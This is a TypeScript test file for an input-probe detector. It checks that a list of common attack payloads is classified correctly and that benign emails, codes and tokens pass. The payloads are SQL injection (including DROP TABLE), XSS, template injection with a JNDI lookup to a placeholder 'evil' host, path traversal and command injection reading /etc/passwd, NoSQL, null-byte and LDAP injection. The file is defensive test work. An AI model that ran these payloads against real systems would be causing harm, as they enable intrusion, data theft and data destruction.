import { describe, expect, it } from "vitest";
import { cleanSample, detectProbe, probeInBody } from "./probe";

describe("detectProbe", () => {
  it("recognises the usual attack payloads", () => {
    const attacks: [string, string][] = [
      ["' OR 1=1 --", "sql_tautology"],
      ["admin' or 'a'='a", "sql_tautology"],
      ["x@y.z' UNION SELECT password FROM app.users--", "sql_union"],
      ["a'; DROP TABLE app.users;--", "sql_statement"],
      ["admin'--", "sql_comment"],
      ["a' AND SLEEP(5)", "sql_function"],
      ["1 or pg_sleep(10)", "sql_function"],
      ["x' from information_schema.tables", "sql_catalog"],
      ['{"$ne": null}', "nosql_operator"],
      ["<script>alert(1)</script>", "script_injection"],
      ['"><img src=x onerror=alert(1)>', "script_injection"],
      ["{{7*7}}", "template_injection"],
      ["${jndi:ldap://evil/a}", "template_injection"],
      ["../../etc/passwd", "path_traversal"],
      ["%2e%2e%2fetc", "path_traversal"],
      ["a@b.c; cat /etc/passwd", "command_injection"],
      ["$(whoami)@x.y", "command_injection"],
      ["admin%00@x.y", "null_byte"],
      ["*)(uid=*))(|(uid=*", "ldap_injection"],
    ];
    for (const [payload, rule] of attacks) expect(detectProbe(payload), payload).toBe(rule);
  });

  it("leaves real email addresses, codes and tokens alone", () => {
    for (const benign of [
      "o'brien@example.org",
      "first.last+erp@club-domain.org",
      "ORLANDO@UNION.EXAMPLE",
      "select.team@example.org",
      "123456",
      "abcde-12345",
      "eyJhbGciOiJFZERTQSJ9.eyJzdWIiOiIxMjMifQ.c2lnbmF0dXJl",
      "dGhpc2lzYXJlc2V0dG9rZW4tdGhhdGlzbG9uZw",
    ]) {
      expect(detectProbe(benign), benign).toBeNull();
    }
  });
});

describe("probeInBody", () => {
  it("never looks at passwords, which may contain anything", () => {
    expect(probeInBody({ email: "ok@example.org", password: "' OR 1=1 --<script>" })).toBeNull();
    expect(probeInBody({ currentPassword: "../../x", newPassword: "{{7*7}}" })).toBeNull();
  });

  it("reports the field, the rule and a length range, never the value (SEC-006)", () => {
    expect(probeInBody({ email: "' or 1=1 --" })).toEqual({ field: "email", rule: "sql_tautology", length: "1-16" });
    expect(probeInBody({ email: { $ne: null } })?.rule).toBe("nosql_operator");
  });

  it("keeps samples short and printable", () => {
    expect(cleanSample("a\u0000b\nc".repeat(100)).length).toBe(160);
    expect(cleanSample("a\u0000b")).toBe("a?b");
  });
});
